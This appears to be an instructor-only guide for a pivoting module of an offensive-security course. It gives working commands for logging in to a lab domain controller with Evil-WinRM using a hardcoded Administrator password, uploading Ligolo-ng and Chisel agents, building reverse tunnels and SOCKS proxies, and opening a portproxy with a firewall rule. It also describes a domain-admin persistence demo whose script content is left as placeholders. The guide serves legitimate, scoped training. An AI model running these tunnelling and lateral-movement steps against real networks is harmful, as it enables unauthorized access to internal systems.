---
id: M11-INSTRUCTOR
title: M11 Instructor Guide
type: instructor-guide
status: in-review
version: "0.9.0"
owner: TCOD
audience: [cadre]
export: exclude
last_reviewed: 2026-08-07
tags: [instructor-guide, pivoting, ligolo-ng, proxychains, chisel, portproxy, persistence-awareness, lab-03]
module: M11
---

# M11 Instructor Guide

> [!danger] Instructor-only
> This guide contains lab-specific addresses, credentials, pivot setup procedures, and controlled demonstration handling. Do not include it in student exports.

## Instructor Preparation

Before delivery, the instructor must:

- read [[02-modules/M11-pivoting-and-persistence/00-module-overview|M11 Module Overview]], [[02-modules/M11-pivoting-and-persistence/02-student-notes|M11 Student Notes]], [[02-modules/M11-pivoting-and-persistence/03-lab-integration|M11 Lab Integration]], [[02-modules/M11-pivoting-and-persistence/04-instructor-checks|M11 Instructor Checks]], and [[02-modules/M11-pivoting-and-persistence/05-references|M11 References]];
- validate LAB-03 using [[../../03-labs/LAB-03-play-ground/03-validation-checklist|LAB-03 Validation Checklist]];
- confirm that the M11 Debian target is deployed on the internal-only network and uses `codec-m11-pivot-web-full-setup-v1.1.zip` or later;
- confirm that the Debian health page reliably returns `CODEC-M11-PIVOT-TARGET:OK`;
- confirm Kali has Ligolo-ng, Evil-WinRM, curl, proxychains4, and Chisel available from approved course tooling;
- confirm the approved Windows Ligolo agent and Chisel Windows binary are available from approved local packages;
- rehearse the Ligolo-ng path from a clean state immediately before delivery;
- decide whether proxychains and portproxy will be shown live or from instructor-captured output;
- decide whether the persistence-awareness demonstration will be shown live, from a controlled recording, or skipped;
- keep all persistence script content placeholder-governed in repository source; and
- prepare a clean evidence-root path for M11 outputs and screenshots.

Do not add real persistence script content to repository source. The instructor-only placeholder asset exists to preserve course structure and demonstrate handling rules, not to publish technique content.

## Required Environment State

### Known-good LAB-03 topology

| System | Relevant interface | Address |
|---|---:|---|
| Kali source system | LAB-03 network | `10.10.10.1/24` |
| `hermanos-dc` | LAB-03 network | `10.10.10.10/24` |
| `hermanos-dc` | M11 internal-only network | `172.16.0.13/24` |
| M11 Debian pivot target | M11 internal-only network | `172.16.0.1/24` |

Expected baseline before pivoting:

```text
Kali can reach hermanos-dc.
hermanos-dc can reach the Debian target.
Kali cannot directly reach the Debian target.
```

Approved target and success indicator:

```text
URL:      http://172.16.0.1/health.txt
Success:  CODEC-M11-PIVOT-TARGET:OK
```

Approved credential for the guided pivot workflow:

```text
Domain:   LOSPOLLOS
Username: Administrator
Password: P@$$w0rd!
```

### Debian target requirement

The Debian web application must be the fixed threaded M11 pivot target package:

```text
codec-m11-pivot-web-full-setup-v1.1.zip or later
```

Required behavior:

```text
HTTP/1.0 200 OK
Server: CODEC-M11-PivotTarget/1.1 Python/3.11.2
CODEC-M11-PIVOT-TARGET:OK
Target: 172.16.0.1/24
Purpose: controlled pivoted-reachability validation only
```

Teaching note:

```text
The v1.1 package uses threaded HTTP handling, HTTP/1.0 / connection-close behavior, and avoids port 80 conflicts such as Apache.
```

## Time-Boxed Delivery Flow

| Segment | Time | Method | Instructor action | Student activity |
|---|---:|---|---|---|
| M10 handoff and M11 boundary | 10 min | Discussion | State that M10 stopped before pivoting and persistence; define M11 as controlled reachability | Identify excluded actions and stop conditions |
| Pivoting mental model and topology | 20 min | Whiteboard / check | Explain access vs reachability; draw Kali → DC → Debian path; validate baseline | Record source, pivot host, target, and approved endpoint |
| Ligolo-ng guided practical | 45 min | Instructor-led student follow-along | Lead the proven Ligolo path; watch route specificity and tunnel state | Follow the commands, validate health endpoint, capture evidence |
| Proxychains and portproxy comparison | 15 min | Instructor quick demo | Show per-tool SOCKS access and single-service forwarding, preferably from clean output if live time is short | Compare method selection and evidence |
| Persistence-awareness overview/demo | 15 min | Brief / optional demo | Explain persistence risk; show placeholder-governed demo only if approved | Observe, validate indicators, record boundary and cleanup note |
| Cleanup, checks, and LAB-03 final state | 15 min | Practical / debrief | Stop tunnels, remove forwards/tool artifacts, record retirement or cleanup state | Complete evidence record and immediate-feedback questions |

### Compression guidance

If the cohort is behind schedule:

1. preserve the Ligolo-ng practical and evidence standard;
2. compress proxychains and portproxy into one comparison board plus captured outputs;
3. compress persistence to theory and boundary only; and
4. do not expand the module beyond the two-hour allocation.

## Segment Guidance

### 1. M10 handoff and M11 boundary

Use this board phrase:

```text
M10: The environment may issue unsafe identity material.
M11: Access still needs controlled reachability and final-state discipline.
```

Boundary emphasis:

- M11 does not reopen AD CS.
- M11 does not reuse M09 credential or ticket material.
- M11 does not authorize broad internal scanning.
- M11 does not authorize unrestricted persistence.
- The approved target is the M11 Debian health endpoint.

### 2. Access is not reachability

Use the mental model:

```text
Kali source system
    |
    | approved direct access
    v
hermanos-dc pivot host
    |
    | approved pivot path
    v
M11 Debian target
```

Ask:

```text
Can Kali reach the DC?
Can the DC reach Debian?
Can Kali reach Debian before the pivot?
What is the smallest approved proof after the pivot?
```

## Ligolo-ng Guided Practical

This is the assessed practical path. Use the proven working path only.

Important conclusions to preserve:

- Do not force a specific Linux route `src`; it does not matter for this lab.
- The hard requirement is that the route to the target uses `dev ligolo`.
- Route only the approved target or approved internal target network.
- For the class workflow, route `172.16.0.1/32`.
- Do not route the Ligolo control network, especially not `10.10.10.0/24`.
- Do not use autoroute multi-selection in the assessed path.
- The agent must connect using the current proxy certificate fingerprint.
- `tunnel_list` must show `INTERFACE = ligolo` and `STATUS = Online`.
- Validate with HTTP/curl, not ping.
- The success proof is the health page response from `http://172.16.0.1/health.txt`.

### 1. Set variables on Kali

Run on Kali:

```bash
export KALI_LAB_IP="10.10.10.1"
export DC_IP="10.10.10.10"
export M11_TARGET="172.16.0.1"
```

Validate Kali interface state:

```bash
ip -br -4 addr
```

Expected relevant interfaces:

```text
eth0    10.0.2.15/24
eth1    10.10.10.1/24
```

The `10.0.2.15` address is the VirtualBox NAT-side address. It is not a blocker for this test. The final route validation only needs to show `dev ligolo`.

### 2. Confirm pre-pivot state from Kali

Run on Kali:

```bash
ping -c 2 "$DC_IP"
curl -m 5 -v "http://$M11_TARGET/health.txt"
```

Expected result:

```text
10.10.10.10 responds.
172.16.0.1 does not return the health page before the pivot.
```

Do not continue if Kali can already reach `172.16.0.1` directly. That means the topology is wrong for the pivot exercise.

### 3. Prepare the Kali working directory

Run on Kali:

```bash
mkdir -p ~/codec-m11-ligolo
cd ~/codec-m11-ligolo
```

Locate the Ligolo proxy and Windows agent binary:

```bash
command -v ligolo-proxy
find /usr -iname '*ligolo*agent*windows*amd64*.exe' 2>/dev/null
```

Copy the Windows agent into the working directory. Adjust the source path if your `find` output is different:

```bash
AGENT_SRC=$(find /usr -iname '*ligolo*agent*windows*amd64*.exe' 2>/dev/null | head -n 1)
cp "$AGENT_SRC" ./ligolo-agent.exe
ls -lh ./ligolo-agent.exe
```

### 4. Start Ligolo proxy on Kali

Run on Kali in Terminal 1:

```bash
cd ~/codec-m11-ligolo
sudo ligolo-proxy -selfcert -laddr 0.0.0.0:11601
```

Inside the Ligolo console, get the current certificate fingerprint:

```text
certificate_fingerprint
```

Copy the fingerprint. Use the fingerprint from the current proxy run only.

> [!warning]
> If the Ligolo proxy is restarted, get a new certificate fingerprint and use that new value when starting the agent.

### 5. Connect to `hermanos-dc` from Kali

Open Kali Terminal 2:

```bash
cd ~/codec-m11-ligolo
evil-winrm -i "$DC_IP" -u Administrator -p 'P@$$w0rd!'
```

Inside Evil-WinRM on `hermanos-dc`, create a staging directory:

```powershell
New-Item -ItemType Directory -Force -Path C:\ProgramData\CODEC-M11
Set-Location C:\ProgramData\CODEC-M11
```

Upload the Ligolo agent:

```powershell
upload ligolo-agent.exe C:\ProgramData\CODEC-M11\ligolo-agent.exe
```

Confirm the file exists:

```powershell
Get-ChildItem C:\ProgramData\CODEC-M11
```

Validate that `hermanos-dc` can reach the Ligolo proxy listener on Kali:

```powershell
Test-NetConnection 10.10.10.1 -Port 11601
```

Expected result:

```text
TcpTestSucceeded : True
```

### 6. Start the Ligolo agent on `hermanos-dc`

In the same Evil-WinRM session, set the Kali IP and the current fingerprint:

```powershell
$Kali = "10.10.10.1"
$Fingerprint = "<CURRENT_LIGOLO_CERTIFICATE_FINGERPRINT>"
```

Start the agent:

```powershell
C:\ProgramData\CODEC-M11\ligolo-agent.exe -connect "${Kali}:11601" -accept-fingerprint $Fingerprint
```

Expected agent-side output:

```text
Connection established
```

Leave this Evil-WinRM session open while the agent is running.

### 7. Select the session and verify agent interfaces

Return to the Ligolo console on Kali Terminal 1.

Select the agent session:

```text
session
```

Select the `LOSPOLLOS\Administrator@hermanos-dc` session.

Display the agent-side interfaces:

```text
ifconfig
```

Expected relevant interfaces:

```text
10.10.10.10/24
172.16.0.13/24
```

Do not continue unless the agent sees `172.16.0.13/24`.

### 8. Create the Ligolo interface and add only the approved target route

In the Ligolo console:

```text
ifcreate --name ligolo
add_route --name ligolo --route 172.16.0.1/32
iflist
tunnel_start --tun ligolo
```

Expected `iflist` route state before or after tunnel start:

```text
ligolo    172.16.0.1/32
```

Do not add either of these routes:

```text
10.10.10.0/24
10.10.10.10/24
```

Those routes break the control path between Kali and the agent.

Validate tunnel binding:

```text
tunnel_list
```

Expected tunnel condition:

```text
INTERFACE = ligolo
STATUS    = Online
```

Do not continue until `tunnel_list` shows the agent bound to the `ligolo` interface.

### 9. Add the Kali host route through Ligolo

Open Kali Terminal 3:

```bash
sudo ip route replace 172.16.0.1/32 dev ligolo
ip route get 172.16.0.1
```

Expected condition:

```text
172.16.0.1 dev ligolo ...
```

The displayed `src` value does not need to be forced. In the tested lab, the working path may display a NAT-side source such as `10.0.2.15`. That is acceptable as long as the route uses `dev ligolo` and the health page returns successfully.

### 10. Validate the pivoted web page

Run on Kali Terminal 3:

```bash
curl -4 --http1.1 --no-keepalive -m 10 -v http://172.16.0.1/health.txt
```

Expected successful result:

```text
HTTP/1.0 200 OK
Server: CODEC-M11-PivotTarget/1.1 Python/3.11.2
CODEC-M11-PIVOT-TARGET:OK
Target: 172.16.0.1/24
Purpose: controlled pivoted-reachability validation only
```

Optional browser check:

```bash
firefox http://172.16.0.1/
```

The approved M11 endpoint is reached when Kali can view the M11 Debian page through the Ligolo-ng pivot via `hermanos-dc`.

### 11. Evidence capture

Run on Kali:

```bash
mkdir -p ~/codec-m11-ligolo/evidence
{
  echo "=== Date ==="
  date
  echo
  echo "=== Route to M11 target ==="
  ip route get 172.16.0.1
  echo
  echo "=== Ligolo validation ==="
  curl -4 --http1.1 --no-keepalive -m 10 -s http://172.16.0.1/health.txt
} | tee ~/codec-m11-ligolo/evidence/m11-ligolo-pivot-evidence.txt
```

Review the evidence:

```bash
cat ~/codec-m11-ligolo/evidence/m11-ligolo-pivot-evidence.txt
```

The evidence should show:

```text
Route to 172.16.0.1 uses dev ligolo.
The health endpoint returns CODEC-M11-PIVOT-TARGET:OK.
```

### 12. Stop and clean up

In the Ligolo console:

```text
tunnel_stop
```

If `tunnel_stop` is not available or the console is unresponsive, stop the proxy with `Ctrl+C`.

On Kali:

```bash
sudo ip route del 172.16.0.1/32 dev ligolo 2>/dev/null || true
sudo ip link delete ligolo 2>/dev/null || true
```

On `hermanos-dc`, stop the agent with `Ctrl+C` in the Evil-WinRM session that is running it.

Optional artifact cleanup on `hermanos-dc`:

```powershell
Remove-Item -Force C:\ProgramData\CODEC-M11\ligolo-agent.exe
```

## Proxychains Quick Demonstration

Proxychains is a per-tool TCP proxying demonstration. Treat it as a comparison method, not a replacement for the required Ligolo practical.

Teaching points:

- Proxychains changes how selected tools open TCP connections.
- Proxychains is not full route-based pivoting.
- Validate proxychains with curl, not ping.
- Nmap through proxychains may report misleading `filtered` results even when curl works.
- Browser use through proxychains is optional and unreliable.
- If browser viewing is shown, prefer manual SOCKS settings in the browser instead of launching Firefox through proxychains.

### Setup variables and proxychains configuration

Run on Kali:

```bash
export KALI_LAB_IP="10.10.10.1"
export DC_IP="10.10.10.10"
export M11_TARGET="172.16.0.1"
export M11_URL="http://172.16.0.1/health.txt"
mkdir -p ~/codec-m11-proxying
cd ~/codec-m11-proxying
```

Confirm starting state:

```bash
ip -br -4 addr
ping -c 2 "$DC_IP"
curl -m 5 -v "$M11_URL"
```

Prepare a local proxychains configuration:

```bash
cat > ~/codec-m11-proxying/proxychains-m11.conf <<'EOF_PROXY'
strict_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000

[ProxyList]
socks5 127.0.0.1 1080
EOF_PROXY
```

### Stage approved Chisel binary

Run on Kali:

```bash
cd ~/codec-m11-proxying
cp /usr/share/chisel-common-binaries/chisel_1.11.5_windows_amd64.exe ./chisel.exe
ls -lh ./chisel.exe
```

If the course tooling folder uses a different filename, copy that approved Windows binary to:

```text
~/codec-m11-proxying/chisel.exe
```

Do not download tooling during class unless explicitly authorized.

### Start Chisel reverse server on Kali

Open Kali Terminal 1:

```bash
cd ~/codec-m11-proxying
sudo pkill -f 'chisel server.*9001' 2>/dev/null || true
chisel server --reverse --host 0.0.0.0 --port 9001
```

Keep this terminal open.

### Connect to `hermanos-dc` and upload `chisel.exe`

Open Kali Terminal 2:

```bash
cd ~/codec-m11-proxying
evil-winrm -i "$DC_IP" -u Administrator -p 'P@$$w0rd!'
```

Inside Evil-WinRM on `hermanos-dc`:

```powershell
New-Item -ItemType Directory -Force -Path C:\ProgramData\CODEC-M11
Set-Location C:\ProgramData\CODEC-M11
upload chisel.exe C:\ProgramData\CODEC-M11\chisel.exe
Get-ChildItem C:\ProgramData\CODEC-M11
```

Confirm `hermanos-dc` can reach Kali Chisel server:

```powershell
Test-NetConnection 10.10.10.1 -Port 9001
```

Expected result:

```text
TcpTestSucceeded : True
```

### Start reverse SOCKS from `hermanos-dc`

In the same Evil-WinRM session:

```powershell
Stop-Process -Name chisel -Force -ErrorAction SilentlyContinue
C:\ProgramData\CODEC-M11\chisel.exe client 10.10.10.1:9001 R:socks
```

Expected Kali Chisel server output:

```text
reverse tunnelling enabled
proxy#R:127.0.0.1:1080=>socks: Listening
```

### Validate through proxychains

On Kali Terminal 3:

```bash
ss -ltnp | grep ':1080' || true
```

Validate the internal target through proxychains:

```bash
cd ~/codec-m11-proxying
proxychains4 -f ./proxychains-m11.conf curl -4 --http1.1 --no-keepalive -m 10 -v "$M11_URL"
```

Expected result includes:

```text
HTTP/1.0 200 OK
CODEC-M11-PIVOT-TARGET:OK
Target: 172.16.0.1/24
Purpose: controlled pivoted-reachability validation only
```

### Proxychains evidence capture

On Kali:

```bash
cd ~/codec-m11-proxying
{
  echo "=== Date ==="
  date
  echo
  echo "=== Proxychains configuration ==="
  cat ./proxychains-m11.conf
  echo
  echo "=== SOCKS listener ==="
  ss -ltnp | grep ':1080' || true
  echo
  echo "=== Proxied HTTP validation ==="
  proxychains4 -f ./proxychains-m11.conf curl -4 --http1.1 --no-keepalive -m 10 -s "$M11_URL"
} | tee ./m11-proxychains-evidence.txt
```

### Proxychains cleanup

In the Evil-WinRM session running Chisel, press:

```text
Ctrl+C
```

Or open another Evil-WinRM session and run:

```powershell
Stop-Process -Name chisel -Force -ErrorAction SilentlyContinue
Remove-Item -Force C:\ProgramData\CODEC-M11\chisel.exe -ErrorAction SilentlyContinue
```

On Kali:

```bash
sudo pkill -f 'chisel server.*9001' 2>/dev/null || true
ss -ltnp | grep ':1080' || true
```

Expected cleanup state:

```text
No active Chisel server.
No SOCKS listener on 127.0.0.1:1080.
```

## Port Forwarding Quick Demonstration

Port forwarding is a single-service demonstration. It is narrower than Ligolo-ng and easier to reason about for one service.

Method model:

```text
Kali -> 10.10.10.10:8081
     -> hermanos-dc portproxy
     -> 172.16.0.1:80
```

### Connect to `hermanos-dc`

On Kali:

```bash
evil-winrm -i "$DC_IP" -d LOSPOLLOS -u Administrator -p 'P@$$w0rd!'
```

Inside Evil-WinRM, confirm that `hermanos-dc` can reach the Debian target:

```powershell
curl.exe -v http://172.16.0.1/health.txt
```

Expected result:

```text
CODEC-M11-PIVOT-TARGET:OK
```

### Create the Windows portproxy rule

Inside Evil-WinRM on `hermanos-dc`:

```powershell
netsh interface portproxy delete v4tov4 listenaddress=10.10.10.10 listenport=8081 2>$null
netsh interface portproxy add v4tov4 listenaddress=10.10.10.10 listenport=8081 connectaddress=172.16.0.1 connectport=80 protocol=tcp
netsh interface portproxy show all
```

Allow inbound access to the forwarded listener:

```powershell
netsh advfirewall firewall delete rule name="CODEC-M11-Portproxy-8081" 2>$null
netsh advfirewall firewall add rule name="CODEC-M11-Portproxy-8081" dir=in action=allow protocol=TCP localip=10.10.10.10 localport=8081
```

Confirm the listener:

```powershell
netstat -ano | findstr :8081
```

Expected result:

```text
hermanos-dc listens on 10.10.10.10:8081 and forwards to 172.16.0.1:80.
```

### Validate the port forward from Kali

On Kali:

```bash
curl -4 --http1.1 --no-keepalive -m 10 -v http://10.10.10.10:8081/health.txt
```

Expected result:

```text
HTTP/1.0 200 OK
CODEC-M11-PIVOT-TARGET:OK
Target: 172.16.0.1/24
Purpose: controlled pivoted-reachability validation only
```

Optional browser validation:

```bash
firefox http://10.10.10.10:8081/
```

Important interpretation:

```text
The browser URL is 10.10.10.10:8081 because Kali is connecting to the forwarded listener on hermanos-dc.
The actual target behind the forward is still 172.16.0.1:80.
```

### Port-forwarding evidence capture

On Kali:

```bash
cd ~/codec-m11-proxying
{
  echo "=== Date ==="
  date
  echo
  echo "=== Port-forwarded HTTP validation ==="
  curl -4 --http1.1 --no-keepalive -m 10 -s http://10.10.10.10:8081/health.txt
} | tee ./m11-port-forward-evidence.txt
```

Inside Evil-WinRM on `hermanos-dc`:

```powershell
netsh interface portproxy show all
```

Evidence should show:

```text
10.10.10.10:8081 forwards to 172.16.0.1:80.
Kali receives the CODEC-M11-PIVOT-TARGET:OK response through the forward.
```

### Port-forward cleanup

Inside Evil-WinRM on `hermanos-dc`:

```powershell
netsh interface portproxy delete v4tov4 listenaddress=10.10.10.10 listenport=8081
netsh advfirewall firewall delete rule name="CODEC-M11-Portproxy-8081"
netsh interface portproxy show all
netstat -ano | findstr :8081
```

Expected cleanup state:

```text
No CODEC-M11 portproxy rule remains.
No firewall rule named CODEC-M11-Portproxy-8081 remains.
No listener remains on 10.10.10.10:8081.
```

## Method Comparison Debrief

| Method | What students access from Kali | What happens behind the pivot | Best validation | M11 treatment |
|---|---|---|---|---|
| Ligolo-ng | `http://172.16.0.1/` | Route-based tunnel carries traffic through the agent | `curl http://172.16.0.1/health.txt` and `ip route get` | Required student follow-along |
| Proxychains + Chisel SOCKS | `proxychains4 curl http://172.16.0.1/health.txt` | SOCKS proxy relays TCP through `hermanos-dc` | Proxied curl output and SOCKS listener | Instructor quick demo |
| Windows portproxy | `http://10.10.10.10:8081/` | `hermanos-dc` forwards one TCP service to `172.16.0.1:80` | Forwarded curl output and `netsh` rule | Instructor quick demo |

Key teaching point:

```text
These methods solve the same reachability problem differently.
Ligolo changes routing.
Proxychains changes how a tool opens TCP connections.
Port forwarding exposes one selected service through the pivot.
```

## Persistence Awareness Demonstration

> [!danger]
> Persistence can create durable access. In M11 it is allowed only as an instructor-directed LAB-03 demonstration, not as a student-controlled expansion path.

Frame this as:

```text
Persistence awareness demonstration
```

Do not frame it as:

```text
Persistence technique lab
```

### Demonstration intent

The approved concept is intentionally simple, noisy, unrealistic, and bounded. It demonstrates that an artifact can recreate a visible account/group state after deletion. It is not designed to teach real-world persistence, stealth, evasion, durable operations, or tradecraft.

The instructor may show the concept by logging on to `hermanos-dc`, opening **Server Manager → Tools → Active Directory Users and Computers**, deleting the created `super.admin` user, waiting for the scheduled task to rerun, and showing that `super.admin` reappears. Students observe, validate indicators, collect evidence, and stop.

### Hard rules

- Students do not write persistence scripts.
- Students do not modify the script.
- Students do not create arbitrary users.
- Students do not modify Domain Admins membership themselves.
- Students do not create scheduled tasks themselves.
- Students do not create registry entries themselves.
- Students only observe the instructor-approved demo, validate indicators, collect evidence, and stop.
- If student follow-along is allowed, it occurs only when time permits and the approved artifact is hosted on the shared Gitea workflow.
- The artifact is removed or LAB-03 is retired at the end.

### Placeholder-governed persistence flow

Use the instructor asset [[02-modules/M11-pivoting-and-persistence/assets/demonstrations/m11-persistence-demo-flow|M11 Persistence Demo Flow]] and the placeholder wrapper [[02-modules/M11-pivoting-and-persistence/assets/demonstrations/m11-creator-ps1-placeholder|M11 Creator PS1 Placeholder]]. Preserve the placeholders exactly:

```powershell
<PLACEHOLDER - CONTENT FOR PS1 persistence script>
```

```text
<PLACEHOLDER - EVIL-WINRM , UPLOAD SCRIPT>
```

```powershell
<PLACEHOLDER - CODE FOR ADDING SCRIPT TO REGISTRY AND SCHEDULED TASKS>
```

```powershell
<PLACEHOLDER - CODE FOR VALIDATION OF SUCCESS>
```

```powershell
<PLACEHOLDER - CLEANUP, REMOVAL FROM REGISTRY>
```

Do not expand these placeholders in course source.

### Demonstration evidence

Students may record:

| Evidence item | Acceptable record |
|---|---|
| Host | `hermanos-dc` |
| Demonstration type | Instructor-led persistence-awareness demonstration |
| Indicator | User/group/task/registry marker observed as directed by instructor |
| Interruption | Instructor deletes or removes selected visible indicator |
| Behavior | Indicator returns or scheduled behavior is observed |
| Boundary | No student-authored script; no modification; no expansion |
| Final state | Artifact removed or LAB-03 retirement recorded |

Do not paste full script content or reusable access details into general notes.

## Troubleshooting

### Ligolo-ng

| Symptom | Check | Fix |
|---|---|---|
| Kali can directly reach `172.16.0.1` before pivot | Lab isolation is broken | Re-check VirtualBox internal-only network attachment |
| Agent connects but target unreachable | `tunnel_list`, `ifconfig`, route table | Confirm `INTERFACE = ligolo`, target route is `172.16.0.1/32`, and agent sees `172.16.0.13/24` |
| Tunnel online but route is wrong | `ip route get 172.16.0.1` | Replace route with `sudo ip route replace 172.16.0.1/32 dev ligolo` |
| Control session dies | Did someone route `10.10.10.0/24`? | Remove wrong route, restart proxy/agent, use only `172.16.0.1/32` |
| Curl hangs or health page is inconsistent | Old Debian web package or port conflict | Use `codec-m11-pivot-web-full-setup-v1.1.zip` or later; ensure no Apache port 80 conflict |
| Ping fails | ICMP may not prove the path | Use HTTP/curl as the authoritative validation |

### Proxychains / Chisel

| Symptom | Check | Fix |
|---|---|---|
| `proxychains4 curl` times out | Is Chisel server running on Kali? | Restart `chisel server --reverse --host 0.0.0.0 --port 9001` |
| No listener on `127.0.0.1:1080` | `ss -ltnp | grep ':1080'` | Restart Windows Chisel client with `R:socks` |
| `Test-NetConnection 10.10.10.1 -Port 9001` fails | Windows cannot reach Kali Chisel server | Check Kali IP, firewall, server process |
| Nmap shows `filtered` | Proxychains and Nmap behavior | Use curl as authoritative evidence |
| Firefox fails but curl works | Browser/proxychains behavior | Use curl or manual browser SOCKS settings only if time permits |

### Portproxy

| Symptom | Check | Fix |
|---|---|---|
| Kali cannot reach `10.10.10.10:8081` | Windows firewall rule | Re-add `CODEC-M11-Portproxy-8081` rule |
| Portproxy rule exists but no listener | IP Helper service or bad rule | Restart IP Helper or recreate rule |
| `hermanos-dc` cannot reach `172.16.0.1` | Internal-only network issue | Validate Debian service and Windows second NIC |
| Debian page hangs | Old web package | Install `codec-m11-pivot-web-full-setup-v1.1.zip` or later |
| Forward still works after class | Cleanup missed | Delete portproxy and firewall rule |

## Safety and Stop Conditions

Stop students immediately if they:

- route `10.10.10.0/24` or unrelated networks through Ligolo;
- scan broad internal ranges through the pivot;
- run Nmap through proxychains as assessed proof;
- continue to additional services after the health page succeeds;
- reuse M09 or M10 materials;
- request certificates or modify AD CS state;
- attempt credential dumping or lateral movement;
- author, modify, or extend persistence content;
- preserve or share reusable tunnel/persistence artifacts outside the lab; or
- leave forwarding or tunnel processes running after the exercise.

Approved M11 endpoint:

```text
The approved source reached the M11 Debian validation page through the approved pivot method, evidence was captured, cleanup or retirement was recorded, and the workflow stopped.
```

## End-of-Module Review

Ask students to state:

1. the approved source system;
2. the approved pivot host;
3. the approved internal target;
4. the method used;
5. the proof that the path worked;
6. the proof that scope did not expand;
7. the cleanup or retirement state; and
8. why persistence remains instructor-directed in M11.

Record any lab instability, proxy tooling drift, browser behavior issues, or persistence-demo decisions in the cohort AAR or improvement backlog.
